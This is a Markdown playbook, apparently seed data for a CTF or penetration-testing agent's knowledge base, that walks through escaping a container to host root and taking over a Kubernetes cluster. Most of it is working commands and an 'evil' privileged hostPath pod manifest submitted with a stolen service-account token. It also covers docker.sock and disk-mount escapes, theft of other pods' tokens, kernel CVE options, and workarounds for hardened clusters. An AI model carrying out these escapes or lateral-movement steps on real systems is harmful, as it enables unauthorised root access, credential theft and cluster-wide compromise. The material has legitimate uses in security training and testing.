# [Seed] Container Escape → Host root (cap_sys_admin / privileged container / docker.sock)

## Scenario category
Penetration testing / cloud native / container security

## Objective overview
You have a shell inside a container (via an application vulnerability / exposed Jenkins / or RCE on K8s). You need to escape from the container to the host and then move laterally to control the entire K8s cluster.

## Full execution chain

1. Reconnaissance immediately after entering the container
   ```bash
   id                                    # am I root?
   cat /proc/self/status | grep CapEff   # check capabilities
   capsh --print                         # same, friendlier output
   ls -la /var/run/docker.sock           # is the Docker socket mounted?
   mount | grep -v proc                  # which host directories are mounted
   cat /proc/1/cgroup                    # docker / containerd / kubepods?
   env | grep -i 'kube\|docker\|aws\|az' # service account / metadata token
   ls /var/run/secrets/kubernetes.io/serviceaccount/  # K8s SA token
   ```
2. Choose an escape path based on the findings:

   **Path A: privileged container (`--privileged`)**
   ```bash
   # mount the host disk directly
   mkdir /host && mount /dev/sda1 /host
   chroot /host
   # you are now root on the host
   ```

   **Path B: cap_sys_admin / cap_dac_read_search**
   ```bash
   # use the release_agent bypass (CVE-2022-0492 class)
   # use cap_sys_admin to mount directly
   ```

   **Path C: docker.sock mounted**
   ```bash
   docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host bash
   ```

   **Path D: the K8s SA token is over-privileged**
   ```bash
   TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
   kubectl --token=$TOKEN auth can-i --list
   # if you can create pods → escape with a privileged pod using hostPID/hostNetwork/hostPath
   ```

   **Path E: kernel exploit (Dirty Pipe / Dirty COW / OverlayFS)**
   ```bash
   uname -a               # check the kernel version
   # pick an existing exploit for the matching CVE
   ```

3. After escaping, look for the next hop on the host
   - kubelet credentials (/var/lib/kubelet)
   - container runtime socket (containerd / dockerd)
   - other pods' tokens
   - hostNetwork → direct access to all cluster service IPs
4. Spread laterally across the whole K8s cluster

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| The container is non-root with empty capabilities | the application layer is well hardened | look for setuid binaries / kernel vulnerabilities / vulnerabilities outside the container | several hours |
| docker.sock visible but not readable | the sock is root:root 660 | add the current uid to the docker group (if there is a setgid program) or use another container | 30min |
| Privileged pod created but the image pull fails | internal cluster, internal docker registry | use an image already present in the cluster (pick any from kube-system) | 20min |
| The K8s SA token has no permissions | the default SA is usually default/restricted | try list pods → find a pod with cluster-admin → steal its SA token | 1h |
| No common tools after chroot | the host is a minimal distribution | mount /proc /dev /sys before chroot; or operate on /host directly from the original namespace | 30min |
| The cluster has PodSecurity Standards | the restricted policy forbids hostPath / privileged | check whether some namespace has a looser admission configuration; find an SA with deployment create permissions | several hours |

## Toolchain findings

- **deepce** automated container escape detection (a single sh script, no dependencies)
- **kdigger** Kubernetes/container reconnaissance tool with structured output
- **peirates** a dedicated K8s penetration TUI
- **kube-hunter** by Aqua, scans clusters for security issues
- **botb (break out the box)** an older container escape tool
- **cdk** the Swiss Army knife of container penetration (a Chinese project covering Chinese cloud provider scenarios)

## Key code/commands

One-shot self-check:

```bash
# Pull deepce (no dependencies)
wget https://github.com/stealthcopter/deepce/raw/main/deepce.sh
chmod +x deepce.sh
./deepce.sh
# output: N escape paths detected
```

Escape by creating a privileged pod with the K8s SA token:

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc

# Check permissions
curl -sk --header "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST -d '{"spec":{"namespace":"default"}}'

# If you can create pods, use hostPath to mount the host
cat <<EOF > evil-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: evil
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: evil
    image: alpine
    command: ["/bin/sh","-c","sleep 999999"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host
  volumes:
  - name: host
    hostPath:
      path: /
EOF

curl -sk --header "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/yaml" \
  -X POST $APISERVER/api/v1/namespaces/default/pods \
  --data-binary @evil-pod.yaml

# Then exec into the evil pod and chroot /host
```

CVE-2022-0492 exploitation (cap_sys_admin + no user namespace):

```bash
# see https://github.com/PaloAltoNetworks/cve-2022-0492
# core: mount cgroup → write release_agent → trigger an empty cgroup → execute in host context
```

## Improvement suggestions for this package

- `CTF-Sandbox-Orchestrator/competition-agent-cloud/` exists; recommend adding `references/k8s-attack-paths.md`
- Add a complete "container escape → cluster takeover" path example to attack-chain
- Add deepce / kdigger / peirates to bootstrap-manifest

## Reusable patterns/script snippets

**5 container escape paths quick reference**:

```text
1. Privileged container        → mount /dev/sda1 /host && chroot /host
2. cap_sys_admin              → CVE-2022-0492 (release_agent) / mount cgroup yourself
3. docker.sock                → docker run -v /:/host alpine chroot /host
4. K8s SA + permissions       → start a hostPath/privileged pod
5. kernel CVE                 → DirtyPipe (CVE-2022-0847) / DirtyCred (CVE-2022-2588) / OverlayFS (CVE-2023-0386)
```

**Must-check after escaping**:

```text
- /var/lib/kubelet/pods/        → steal other pods' SA tokens
- /var/lib/docker/              → see the list of running containers
- ip addr                        → use hostNetwork to reach service IPs directly
- crictl ps                      → containerd container list
- ps -ef --forest                → find kubelet / dockerd startup arguments (including tokens)
```

## Evolution actions
- [ ] Add k8s-attack-paths.md to CTF-Sandbox-Orchestrator/competition-agent-cloud
- [ ] Add the container escape → cluster takeover path to attack-chain
- [ ] Add deepce/kdigger/peirates to bootstrap-manifest

## Environment info
- Attack position: inside a container (any shell entry point works)
- Target: K8s 1.24+ / Docker 20+ / containerd 1.6+
- Kernel: depends on the target; watch the time windows of CVE-2022-0492 / CVE-2022-0847 / CVE-2023-0386

## Redaction requirements
This entry is seed data, written based on public container/K8s security research, and does not involve any real cluster.
